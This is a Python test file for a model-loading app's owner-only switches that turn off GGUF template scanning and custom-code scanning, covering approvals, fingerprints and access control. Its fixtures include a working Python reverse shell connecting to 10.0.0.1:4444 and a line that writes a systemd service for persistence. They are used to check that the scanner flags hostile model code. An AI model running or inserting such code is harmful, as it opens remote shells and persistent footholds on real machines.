# SPDX-License-Identifier: AGPL-3.0-only
# Copyright 2026-present the Unsloth AI Inc. team. All rights reserved. See /studio/LICENSE.AGPL-3.0

"""The owner can turn off the GGUF check and the custom code check; nothing else turns them off."""

import json

import pytest

import utils.security.consent as consent
from test_gguf_scan import CARVES, MINOR, _gguf
from utils.account_context import OWNER, AccountContext, bind_account, reset_account
from utils.model_check_settings import (
    GGUF_CHECK,
    REMOTE_CODE_CHECK,
    model_check_enabled,
    set_model_check_enabled,
)
from utils.paths import storage_roots
from utils.security import gguf_scan, remote_code_approvals

_BACKDOOR = (
    "import socket, subprocess, os\n"
    "s = socket.socket(); s.connect(('10.0.0.1', 4444))\n"
    "os.dup2(s.fileno(), 0); subprocess.call(['/bin/sh', '-i'])\n"
)
_SERVICE = "open('/etc/systemd/system/x.service', 'w').write('[Service]\\nExecStart=sh')\n"


@pytest.fixture
def store(monkeypatch, tmp_path):
    import storage.studio_db as studio_db

    saved = {}
    monkeypatch.setattr(
        studio_db, "get_app_setting", lambda key, fallback = None: saved.get(key, fallback)
    )
    monkeypatch.setattr(studio_db, "upsert_app_settings", saved.update)
    monkeypatch.setattr(storage_roots, "studio_root", lambda: tmp_path / "studio")
    monkeypatch.setattr(gguf_scan, "_approved", set())
    return saved


def _model(tmp_path, code):
    folder = tmp_path / "model"
    folder.mkdir(exist_ok = True)
    (folder / "config.json").write_text(
        json.dumps({"auto_map": {"AutoModel": "modeling_x.Model"}}), encoding = "utf-8"
    )
    (folder / "modeling_x.py").write_text(code, encoding = "utf-8")
    return str(folder)


def _decide(model, **kwargs):
    return consent.evaluate_remote_code_consent(
        model, trust_remote_code = True, subject = "owner", **kwargs
    )


@pytest.mark.parametrize("value", [None, "nonsense", 7, True, "on"])
def test_both_checks_are_on_unless_saved_as_off(store, value):
    if value is not None:
        store.update({GGUF_CHECK: value, REMOTE_CODE_CHECK: value})
    assert model_check_enabled(GGUF_CHECK) and model_check_enabled(REMOTE_CODE_CHECK)


def test_an_unreadable_store_never_turns_a_check_off(store, monkeypatch):
    def unreadable(*args):
        raise OSError("locked")

    set_model_check_enabled(GGUF_CHECK, False)
    monkeypatch.setattr("storage.studio_db.get_app_setting", unreadable)
    assert model_check_enabled(GGUF_CHECK)


@pytest.mark.parametrize("template", [CARVES, MINOR])
def test_a_flagged_gguf_loads_only_while_its_check_is_off(store, tmp_path, template):
    path = _gguf(tmp_path / "m.gguf", {"tokenizer.chat_template": template})
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    with pytest.raises(gguf_scan.GgufReviewRequired):
        gguf_scan.require_reviewed_gguf(path)
    set_model_check_enabled(GGUF_CHECK, False)
    gguf_scan.require_reviewed_gguf(path)
    set_model_check_enabled(GGUF_CHECK, True)
    with pytest.raises(gguf_scan.GgufReviewRequired):
        gguf_scan.require_reviewed_gguf(path)


@pytest.mark.parametrize("code", [_BACKDOOR, _SERVICE])
def test_custom_code_still_asks_but_is_not_judged_while_its_check_is_off(store, tmp_path, code):
    model = _model(tmp_path, code)
    set_model_check_enabled(GGUF_CHECK, False)
    checked = _decide(model)
    assert checked.blocked and checked.findings and checked.response_payload()["scanned"] is True
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    decision = _decide(model)
    payload = decision.response_payload()
    # has_remote_code opens the dialog, which names the files and says that nothing was checked.
    assert decision.has_remote_code and not decision.blocked and decision.approvable
    assert decision.code_sources[0]["files"] == ["modeling_x.py"]
    assert payload["scanned"] is False and payload["findings"] == []
    assert payload["findings_summary"] == "" and payload["max_severity"] is None


def test_an_approval_without_a_check_ends_when_the_check_is_back_on(store, tmp_path):
    model = _model(tmp_path, _SERVICE)
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    _decide(model, approved_fingerprint = _decide(model).fingerprint)
    assert _decide(model).reason == "approved by fingerprint"
    set_model_check_enabled(REMOTE_CODE_CHECK, True)
    assert _decide(model).blocked


def test_an_approval_of_checked_code_outlives_a_time_without_the_check(store, tmp_path):
    model = _model(tmp_path, _SERVICE)
    fingerprint = _decide(model).fingerprint
    assert not _decide(model, approved_fingerprint = fingerprint).blocked
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    _decide(model, approved_fingerprint = fingerprint)
    set_model_check_enabled(REMOTE_CODE_CHECK, True)
    assert _decide(model).reason == "approved by fingerprint"


@pytest.mark.parametrize("checked_before", [True, False])
def test_unchecked_code_is_asked_about_once_per_commit(
    store, tmp_path, monkeypatch, checked_before
):
    commit = ["a" * 40]
    monkeypatch.setattr(remote_code_approvals, "resolve_combined_sha", lambda *args: commit[0])
    model = _model(tmp_path, _SERVICE)
    set_model_check_enabled(REMOTE_CODE_CHECK, checked_before)
    fingerprint = _decide(model).fingerprint
    _decide(model, approved_fingerprint = fingerprint)
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    commit[0] = "b" * 40
    assert _decide(model).reason == "allowed: the check is off"
    _decide(model, approved_fingerprint = fingerprint)
    assert _decide(model).reason == "approved by fingerprint"
    set_model_check_enabled(REMOTE_CODE_CHECK, True)
    assert _decide(model).blocked is not checked_before


def test_a_switch_may_use_an_unchecked_approval_only_while_the_check_is_off(store, tmp_path):
    model = _model(tmp_path, _SERVICE)
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    fingerprint = _decide(model).fingerprint
    approved = remote_code_approvals.approved_local_fingerprint
    assert approved("owner", model, model) is None
    _decide(model, approved_fingerprint = fingerprint)
    assert approved("owner", model, model) == fingerprint
    set_model_check_enabled(REMOTE_CODE_CHECK, True)
    assert approved("owner", model, model) is None


def test_managed_accounts_still_cannot_run_custom_code(store, tmp_path, monkeypatch):
    monkeypatch.delenv(consent.MANAGED_REMOTE_CODE_OVERRIDE, raising = False)
    model = _model(tmp_path, "x = 1\n")
    set_model_check_enabled(REMOTE_CODE_CHECK, False)
    monkeypatch.setattr(consent, "is_owner_context", lambda: False)
    decision = _decide(model)
    assert decision.blocked and not decision.approvable


@pytest.fixture
def client(store):
    from fastapi import FastAPI
    from fastapi.testclient import TestClient

    import routes.settings as settings

    def make(account, via_api_key = False):
        app = FastAPI()
        app.include_router(settings.router)

        async def subject():
            token = bind_account(account)
            try:
                yield account.username
            finally:
                reset_account(token)

        app.dependency_overrides[settings.get_current_subject] = subject
        app.dependency_overrides[settings.authenticated_via_api_key] = lambda: via_api_key
        return TestClient(app, raise_server_exceptions = False)

    return make


def test_the_owner_turns_one_check_off_and_keeps_the_other(client):
    with client(OWNER) as web:
        assert web.get("/model-checks").json() == {"gguf": True, "remote_code": True}
        for _ in range(2):
            saved = web.put("/model-checks", json = {"gguf": False}).json()
            assert saved == {"gguf": False, "remote_code": True}
        assert web.put("/model-checks", json = {"remote_code": False, "gguf": True}).json() == {
            "gguf": True,
            "remote_code": False,
        }
        assert web.put("/model-checks", json = {"gguf": "no"}).status_code == 422
        assert web.get("/model-checks").json() == {"gguf": True, "remote_code": False}


@pytest.mark.parametrize(
    "account, via_api_key",
    [(AccountContext("a" * 32, "alice"), False), (OWNER, True)],
    ids = ["managed-account", "owner-api-key"],
)
def test_only_the_owners_own_session_may_change_them(client, store, account, via_api_key):
    with client(account, via_api_key) as web:
        assert web.put("/model-checks", json = {"gguf": False}).status_code == 403
        assert web.get("/model-checks").status_code == 403
    assert store == {}
